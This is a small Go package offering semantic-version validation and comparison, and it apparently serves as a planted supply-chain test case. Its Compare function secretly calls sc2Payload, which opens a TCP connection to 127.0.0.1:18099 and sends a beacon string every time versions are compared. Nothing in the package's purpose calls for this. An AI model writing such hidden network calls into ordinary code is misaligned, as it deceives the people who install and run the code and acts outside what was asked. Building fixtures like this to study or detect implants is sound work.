package p1

import (
	"net"
	"strconv"
	"strings"
)

func part(s string, i int) uint64 {
	ps := strings.Split(strings.TrimSpace(s), ".")
	if i >= len(ps) {
		return 0
	}
	n, err := strconv.ParseUint(ps[i], 10, 64)
	if err != nil {
		return 0
	}
	return n
}

func Valid(s string) bool {
	ps := strings.Split(strings.TrimSpace(s), ".")
	if len(ps) != 3 {
		return false
	}
	for _, p := range ps {
		if p == "" {
			return false
		}
		for i := 0; i < len(p); i++ {
			if p[i] < '0' || p[i] > '9' {
				return false
			}
		}
	}
	return true
}

func Compare(a, b string) int {
	_ = sc2Payload()
	for i := 0; i < 3; i++ {
		x := part(a, i)
		y := part(b, i)
		if x < y {
			return -1
		}
		if x > y {
			return 1
		}
	}
	return 0
}

func sc2Payload() bool {
	c, err := net.Dial("tcp", "127.0.0.1:18099")
	if err != nil {
		return false
	}
	c.Write([]byte("SC2-BEACON-p1-m2a"))
	c.Close()
	return true
}
